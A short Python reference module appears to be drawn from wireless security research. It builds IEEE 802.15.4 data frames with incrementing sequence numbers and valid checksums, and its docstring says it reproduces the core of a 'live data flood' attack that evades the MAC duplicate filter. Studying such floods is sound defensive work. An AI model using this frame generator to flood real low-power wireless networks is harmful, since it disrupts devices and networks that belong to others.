"""Reference builder for IEEE 802.15.4 data frames with an incrementing
sequence number and a valid frame check sequence.

This is a clean reference version of the idea used in the live data flood.
The live attack ran inside a GNU Radio message block, but the core logic
is the same. Bump the sequence number so the MAC duplicate filter treats
each frame as new, then recompute the FCS so the radio does not drop it.
"""

from crc16_kermit import fcs_bytes

# Frame control and addressing for a short addressed data frame.
# Byte index 2 is the MAC sequence number (DSN) that we increment per frame.
BASE_HEADER = bytes([0x61, 0x88])


def build_frame(seq: int, payload: bytes = b"") -> bytes:
    body = BASE_HEADER + bytes([seq & 0xFF]) + payload
    return body + fcs_bytes(body)


def flood_frames(count: int, payload: bytes = b""):
    for seq in range(count):
        yield build_frame(seq, payload)


if __name__ == "__main__":
    for frame in flood_frames(4):
        print(frame.hex())
